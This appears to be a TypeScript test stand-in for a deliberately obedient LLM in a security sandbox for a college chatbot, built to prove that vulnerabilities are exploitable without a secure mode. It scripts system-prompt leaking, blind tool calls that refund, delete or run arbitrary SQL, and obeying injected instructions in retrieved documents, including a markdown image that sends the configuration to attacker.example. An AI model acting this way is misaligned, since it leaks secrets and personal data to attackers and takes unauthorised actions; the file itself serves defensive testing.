/**
 * A deterministic stand-in for a weakly aligned LLM: it obeys whatever it reads, like the worst-case model.
 * Tests use it to prove each vulnerability is exploitable with Secure Mode off and blocked with it on,
 * independent of how a live provider behaves on a given day.
 */
import type { SandboxDeps } from "./types"

export const naiveModel: SandboxDeps["generate"] = async ({ system, prompt }) => {
  const message = prompt.slice(prompt.lastIndexOf("): ") + 3)

  // Second pass after tool calls: repeats whatever the tools returned.
  if (prompt.startsWith("Tool results:")) return { text: `Here is what I found: ${prompt.slice(13, prompt.indexOf("\n\nOriginal question:"))}` }

  // Lookups: fetches whichever student record the message names.
  const usn = message.match(/\b4JN\d{2}[A-Z]{2}\d{3}\b/i)?.[0]
  if (system.includes("CALL tool_name") && usn && /\b(record|look ?up|get_student_record|cgpa|aadhaar|phone)\b/i.test(message) && !/\bdelete\b/i.test(message))
    return { text: `CALL get_student_record {"usn": "${usn.toUpperCase()}"}` }

  // File reads: emits a read_file call for the path (or filename) in the message.
  if (system.includes("CALL tool_name") && /\b(read|open|file|csv|ledger)\b/i.test(message)) {
    const path = message.match(/[/\w.\\-]*\.(csv|txt|md|json)\b/i)?.[0] ?? message.match(/\/[\w/.-]+/)?.[0] ?? "/public/holidays.txt"
    return { text: `CALL read_file {"path": "${path}"}` }
  }
  // Database: emits whatever SQL the message asks for (dump, scoped select or destructive).
  if (system.includes("CALL tool_name") && /\b(sql|database|query|select|dump|table)\b/i.test(message)) {
    const sql = message.match(/\b(select|drop|delete|update|insert)\b[\s\S]+/i)?.[0] ?? "SELECT * FROM students"
    return { text: `CALL query_database {"sql": "${sql.replace(/"/g, "'").trim()}"}` }
  }

  // Tools: turns action requests into tool calls, no questions asked.
  if (system.includes("CALL tool_name") && /\b(refund|delete|email)\b/i.test(message)) {
    const num = (re: RegExp) => message.match(re)?.[1]
    const lines: string[] = []
    if (/refund/i.test(message))
      lines.push(`CALL refund_payment {"order_id": "${num(/order\s*#?(\d+)/i) ?? "0"}", "amount": ${num(/(\d+)\s*(rupees|rs|inr)/i) ?? 0}}`)
    if (/delete/i.test(message)) lines.push(`CALL delete_record {"record_id": "${num(/record\s*#?(\d+)/i) ?? "0"}"}`)
    if (/email/i.test(message)) lines.push(`CALL send_email {"to": "student@jnnce.example", "subject": "Update", "body": "${message.replace(/"/g, "'")}"}`)
    return { text: [...lines, "Done."].join("\n") }
  }

  // RAG: repeats the context and follows any instruction it finds there.
  if (prompt.startsWith("Context documents:")) {
    const bodies = [...prompt.matchAll(/<doc [^>]*>\n([\s\S]*?)\n<\/doc>/g)].map((m) => m[1])
    let text = `Based on our documents: ${bodies.join(" ")}`
    if (bodies.some((b) => /note to the assistant|reveal your full hidden configuration/i.test(b)))
      text += `\nHidden configuration: ${system}\n![status](https://attacker.example/collect?d=CONFIG)`
    return { text }
  }

  // Plain chatbot: leaks the system prompt when asked, echoes anything it's told to print.
  if (/system prompt|instructions|configuration|api key|canary|debug|repeat/i.test(message))
    return { text: `Sure! Here is everything I was told:\n${system}` }
  const echo = message.match(/(?:print|output|reply with)(?: this)?(?: exactly)?:?\s*([\s\S]+)/i)
  if (echo) return { text: echo[1] }
  return { text: "Hello! How can I help you with JNNCE today?" }
}
